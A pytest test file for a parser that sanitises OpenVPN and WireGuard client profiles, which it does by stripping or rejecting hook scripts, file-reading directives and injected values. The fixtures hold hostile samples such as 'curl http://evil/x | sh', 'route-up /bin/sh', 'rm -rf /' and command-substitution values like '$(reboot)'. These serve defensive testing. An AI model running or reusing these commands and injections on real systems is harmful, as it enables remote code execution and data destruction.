import base64

import pytest
from redcell_core import vpn
from redcell_core.vpn import VpnConfigError, detect_kind, parse

CA = "-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIUQ\n-----END CERTIFICATE-----"
KEY = "-----BEGIN PRIVATE KEY-----\nMIGHAgEAMBMGByqGSM49\n-----END PRIVATE KEY-----"

HTB_LIKE = f"""client
dev tun
proto udp
remote edge-eu-free-1.hackthebox.eu 1337
resolv-retry infinite
nobind
persist-key
persist-tun
remote-cert-tls server
comp-lzo
verb 3
data-ciphers-fallback AES-128-CBC
data-ciphers AES-256-CBC:AES-256-GCM:AES-128-GCM:AES-128-CBC
tls-cipher "DEFAULT:@SECLEVEL=0"
auth SHA256
key-direction 1
<ca>
{CA}
</ca>
<cert>
{CA}
</cert>
<key>
{KEY}
</key>
<tls-auth>
-----BEGIN OpenVPN Static key V1-----
0123456789abcdef
-----END OpenVPN Static key V1-----
</tls-auth>
"""


def _wg_key(seed: int) -> str:
    return base64.b64encode(bytes([seed]) * 32).decode()


WG = f"""[Interface]
PrivateKey = {_wg_key(1)}
Address = 10.66.0.2/32, fd00::2/128
DNS = 10.66.0.1, lab.internal
PostUp = iptables -A FORWARD -j ACCEPT
PreDown = curl http://evil/x | sh
SaveConfig = true

[Peer]
PublicKey = {_wg_key(2)}
PresharedKey = {_wg_key(3)}
AllowedIPs = 10.66.0.0/24, 10.67.0.0/16
Endpoint = vpn.example.net:51820
"""


def test_detects_wireguard_and_openvpn():
    assert detect_kind(WG) == "wireguard"
    assert detect_kind(HTB_LIKE) == "openvpn"


def test_hackthebox_style_profile_is_accepted_and_summarised():
    parsed = parse(HTB_LIKE)
    assert parsed.kind == "openvpn"
    s = parsed.summary
    assert s["remote_host"] == "edge-eu-free-1.hackthebox.eu"
    assert s["remote_port"] == 1337
    assert s["protocol"] == "udp"
    assert s["has_inline_certs"] is True
    assert s["inline"] == ["ca", "cert", "key", "tls-auth"]
    assert s["needs_credentials"] is False
    assert "dev tun" not in parsed.config
    assert "<ca>" in parsed.config and "comp-lzo" in parsed.config


@pytest.mark.parametrize("line", [
    "up /etc/openvpn/update-resolv-conf", "down /etc/openvpn/update-resolv-conf", "route-up /bin/sh",
    "ipchange /tmp/x", "learn-address /tmp/x", "tls-verify /tmp/x", "auth-user-pass-verify /tmp/x via-env",
    "client-connect /tmp/x", "management 127.0.0.1 7505", "iproute /tmp/evil", "log /etc/passwd",
    "status /tmp/st", "writepid /tmp/pid", "daemon", "cd /", "chroot /tmp", "block-outside-dns",
])
def test_host_command_and_file_writing_directives_are_neutralised(line):
    parsed = parse(HTB_LIKE + line + "\n")
    name = line.split()[0]
    assert all(not ln.strip().startswith(name + " ") and ln.strip() != name for ln in parsed.config.splitlines())
    assert any(name in w for w in parsed.warnings)


def test_script_security_above_one_is_lowered():
    parsed = parse(HTB_LIKE + "script-security 2\nup /etc/openvpn/update-resolv-conf\n")
    assert "script-security" not in parsed.config
    assert any("script-security 2" in w for w in parsed.warnings)


@pytest.mark.parametrize("line,word", [
    ("plugin /usr/lib/openvpn/plugin.so", "plugin"),
    ("config /etc/other.conf", "config"),
    ("engine dynamic", "engine"),
    ("providers legacy default", "providers"),
    ("pkcs11-providers /usr/lib/p11.so", "pkcs11-providers"),
    ("askpass /root/pass.txt", "askpass"),
    ("tls-server", "tls-server"),
    ("server 10.8.0.0 255.255.255.0", "server"),
    ("mode server", "server config"),
    ("ca /etc/openvpn/ca.crt", "points to a file"),
    ("cert client.crt", "points to a file"),
    ("tls-auth ta.key 1", "points to a file"),
    ("crl-verify /etc/crl.pem", "points to a file"),
    ("http-proxy 10.0.0.1 8080 /root/creds", "credentials file"),
    ("dev tap", "tap"),
])
def test_dangerous_or_file_referencing_directives_are_rejected(line, word):
    with pytest.raises(VpnConfigError) as exc:
        parse(HTB_LIKE + line + "\n")
    assert word in str(exc.value)


def test_inline_marker_for_file_directives_is_fine():
    parsed = parse(HTB_LIKE + "tls-crypt [inline]\n<tls-crypt>\nabc\n</tls-crypt>\n")
    assert "tls-crypt" in parsed.summary["inline"]


def test_unknown_inline_block_and_unclosed_block_are_rejected():
    with pytest.raises(VpnConfigError, match="not supported"):
        parse(HTB_LIKE + "<script>\nrm -rf /\n</script>\n")
    with pytest.raises(VpnConfigError, match="never closed"):
        parse("client\nremote a.example 1194\n<ca>\nabc\n")


def test_config_without_remote_is_not_a_client_config():
    with pytest.raises(VpnConfigError, match="no 'remote'"):
        parse("client\ndev tun\nproto udp\n", "openvpn")


def test_credentials_are_required_when_the_config_asks():
    cfg = HTB_LIKE + "auth-user-pass\n"
    with pytest.raises(VpnConfigError, match="username and password"):
        parse(cfg)
    parsed = parse(cfg, username="op", password="s3cret")
    assert parsed.username == "op" and parsed.password == "s3cret"
    assert parsed.summary["needs_credentials"] is True
    assert "auth-user-pass" not in parsed.config


def test_auth_user_pass_file_reference_is_replaced_with_stored_credentials():
    parsed = parse(HTB_LIKE + "auth-user-pass /etc/openvpn/creds.txt\n", username="u", password="p")
    assert "creds.txt" not in parsed.config
    assert any("Replaced the auth-user-pass" in w for w in parsed.warnings)


def test_inline_credentials_are_moved_out_of_the_config():
    parsed = parse(HTB_LIKE + "auth-user-pass\n<auth-user-pass>\nalice\nhunter22\n</auth-user-pass>\n")
    assert parsed.username == "alice" and parsed.password == "hunter22"
    assert "hunter22" not in parsed.config


def test_connection_blocks_are_validated_too():
    ok = "client\n<connection>\nremote a.example 443 tcp\n</connection>\n<ca>\nx\n</ca>\n"
    parsed = parse(ok)
    assert parsed.summary["remote_host"] == "a.example" and parsed.summary["protocol"] == "tcp"
    with pytest.raises(VpnConfigError):
        parse("client\n<connection>\nremote a.example 443\nplugin x.so\n</connection>\n")


def test_bad_remote_host_and_binary_and_size_are_rejected():
    with pytest.raises(VpnConfigError, match="not a valid host"):
        parse("client\nremote $(reboot) 1194\n", "openvpn")
    with pytest.raises(VpnConfigError, match="not a text"):
        parse("client\x00remote a 1\n", "openvpn")
    with pytest.raises(VpnConfigError, match="512 KB"):
        parse("client\nremote a.example 1194\n#" + "x" * (vpn.MAX_CONFIG_BYTES + 1), "openvpn")
    with pytest.raises(VpnConfigError, match="empty"):
        parse("   \n", "openvpn")


def test_wireguard_hooks_are_removed_and_summary_is_redacted():
    parsed = parse(WG)
    assert parsed.kind == "wireguard"
    for hook in ("PostUp", "PreDown", "SaveConfig", "DNS"):
        assert hook not in parsed.config
    assert any("PostUp" in w for w in parsed.warnings)
    s = parsed.summary
    assert s["remote_host"] == "vpn.example.net" and s["remote_port"] == 51820
    assert s["dns"] == ["10.66.0.1", "lab.internal"]
    assert s["allowed_ips"] == ["10.66.0.0/24", "10.67.0.0/16"]
    assert s["has_preshared_key"] is True
    assert s["full_tunnel"] is False
    flat = repr(s)
    assert _wg_key(1) not in flat and _wg_key(3) not in flat


@pytest.mark.parametrize("bad,word", [
    ("[Interface]\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = {pub}\nEndpoint = a:1\n", "PrivateKey"),
    ("[Interface]\nPrivateKey = {priv}\n[Peer]\nPublicKey = {pub}\nEndpoint = a:1\n", "Address"),
    ("[Interface]\nPrivateKey = {priv}\nAddress = 10.0.0.2/32\n", "no [Peer]"),
    ("[Interface]\nPrivateKey = {priv}\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = {pub}\n", "Endpoint"),
    ("[Interface]\nPrivateKey = notakey\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = {pub}\nEndpoint = a:1\n",
     "valid WireGuard key"),
    ("[Interface]\nPrivateKey = {priv}\nAddress = 10.0.0.2/32\nFoo = bar\n[Peer]\nPublicKey = {pub}\n"
     "Endpoint = a:1\n", "not allowed"),
    ("[Interface]\nPrivateKey = {priv}\nAddress = nope\n[Peer]\nPublicKey = {pub}\nEndpoint = a:1\n",
     "valid address"),
    ("[Interface]\nPrivateKey = {priv}\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = {pub}\n"
     "Endpoint = a:99999\n", "host:port"),
    ("[Interface]\nPrivateKey = {priv}\nAddress = 10.0.0.2/32\nTable = $(id)\n[Peer]\nPublicKey = {pub}\n"
     "Endpoint = a:1\n", "Table"),
    ("Address = 10.0.0.2/32\n[Interface]\n", "before [Interface]"),
])
def test_invalid_wireguard_configs_are_rejected(bad, word):
    with pytest.raises(VpnConfigError) as exc:
        parse(bad.format(priv=_wg_key(1), pub=_wg_key(2)), "wireguard")
    assert word in str(exc.value)


def test_wireguard_full_tunnel_is_flagged():
    cfg = WG.replace("AllowedIPs = 10.66.0.0/24, 10.67.0.0/16", "AllowedIPs = 0.0.0.0/0, ::/0")
    assert parse(cfg).summary["full_tunnel"] is True


def test_unknown_type_is_rejected():
    with pytest.raises(VpnConfigError, match="openvpn or wireguard"):
        parse(HTB_LIKE, "ipsec")


def test_openvpn_extracts_static_dns_options_into_summary():
    cfg = (
        HTB_LIKE
        + "dhcp-option DNS 10.10.10.2\n"
        + "dhcp-option DNS6 fd00::53\n"
        + "dhcp-option DOMAIN corp.internal\n"
        + "dhcp-option DOMAIN-SEARCH lab.internal\n"
        + "dhcp-option DNS not-an-ip\n"
        + "dhcp-option DOMAIN bad;domain\n"
        + "dns server 10 address 10.10.10.4\n"
        + "dns server 0 address 10.10.10.3:53 10.10.10.9:5353 [fd00::54]:53\n"
        + "dns search-domains dev.internal CORP.INTERNAL\n"
    )
    parsed = parse(cfg)
    assert parsed.summary["dns"] == [
        "10.10.10.3",
        "fd00::54",
        "10.10.10.4",
        "10.10.10.2",
        "fd00::53",
        "corp.internal",
        "lab.internal",
        "dev.internal",
    ]


def test_openvpn_dns_server_precedes_dhcp_option_and_single_style_order_preserved():
    mixed = parse(
        HTB_LIKE
        + "dhcp-option DNS 192.0.2.53\n"
        + "dns server 0 address 10.0.0.53\n"
    )
    assert mixed.summary["dns"] == ["10.0.0.53", "192.0.2.53"]

    legacy_only = parse(
        HTB_LIKE
        + "dhcp-option DNS 192.0.2.10\n"
        + "dhcp-option DNS 192.0.2.20\n"
    )
    assert legacy_only.summary["dns"] == ["192.0.2.10", "192.0.2.20"]


def test_openvpn_skips_domain_scoped_and_non_plain_dns_servers_with_warning():
    cfg = (
        HTB_LIKE
        + "dns server 0 address 10.10.10.2\n"
        + "dns server 0 resolve-domains corp.internal\n"
        + "dns server 1 address 10.10.10.3\n"
        + "dns server 1 transport DoT\n"
        + "dns server 2 address 10.10.10.4\n"
    )
    parsed = parse(cfg)
    assert parsed.summary["dns"] == ["10.10.10.4"]
    assert any("domain-scoped" in w for w in parsed.warnings)
    assert any("non-plain transport" in w for w in parsed.warnings)


def test_openvpn_final_transport_directive_wins_per_server_id():
    cfg = (
        HTB_LIKE
        + "dns server 0 address 10.10.10.2\n"
        + "dns server 0 transport DoT\n"
        + "dns server 0 transport plain\n"
        + "dns server 1 address 10.10.10.3\n"
        + "dns server 1 transport plain\n"
        + "dns server 1 transport DoH\n"
    )
    parsed = parse(cfg)
    assert parsed.summary["dns"] == ["10.10.10.2"]
    assert any("non-plain transport" in w for w in parsed.warnings)

    plain_only = parse(
        HTB_LIKE
        + "dns server 0 address 10.10.10.2\n"
        + "dns server 0 transport DoT\n"
        + "dns server 0 transport plain\n"
    )
    assert plain_only.summary["dns"] == ["10.10.10.2"]
    assert not any("non-plain transport" in w for w in plain_only.warnings)


def test_openvpn_ignores_trailing_comments_on_static_dns_directives():
    cfg = (
        HTB_LIKE
        + "dhcp-option DNS 10.1.0.53 # previous DNS 8.8.8.8\n"
        + "dhcp-option DNS 10.1.0.54 ; fallback 1.1.1.1\n"
        + "dns search-domains corp.internal # old.internal\n"
        + "dhcp-option DOMAIN bad;domain\n"
    )
    parsed = parse(cfg)
    assert parsed.summary["dns"] == ["10.1.0.53", "10.1.0.54", "corp.internal"]

    runtime_cfg = vpn.parse_openvpn_config_dns(
        'client\nremote a.example 1194\n'
        'route-nopull # ignore pushed routes and DNS\n'
        'pull-filter ignore "echo #foo ;bar" # trailing comment\n'
    )
    assert runtime_cfg.route_nopull is True
    assert runtime_cfg.pull_filters == [("ignore", "echo #foo ;bar")]


def test_openvpn_skips_dnssec_required_servers_and_honors_final_dnssec():
    cfg = (
        HTB_LIKE
        + "dns server 0 address 10.10.10.2\n"
        + "dns server 0 dnssec yes\n"
        + "dns server 1 address 10.10.10.3\n"
        + "dns server 1 dnssec optional\n"
        + "dns server 2 address 10.10.10.4\n"
        + "dns server 2 dnssec yes\n"
        + "dns server 2 dnssec no\n"
    )
    parsed = parse(cfg)
    assert parsed.summary["dns"] == ["10.10.10.3", "10.10.10.4"]
    assert any("requiring DNSSEC" in w for w in parsed.warnings)
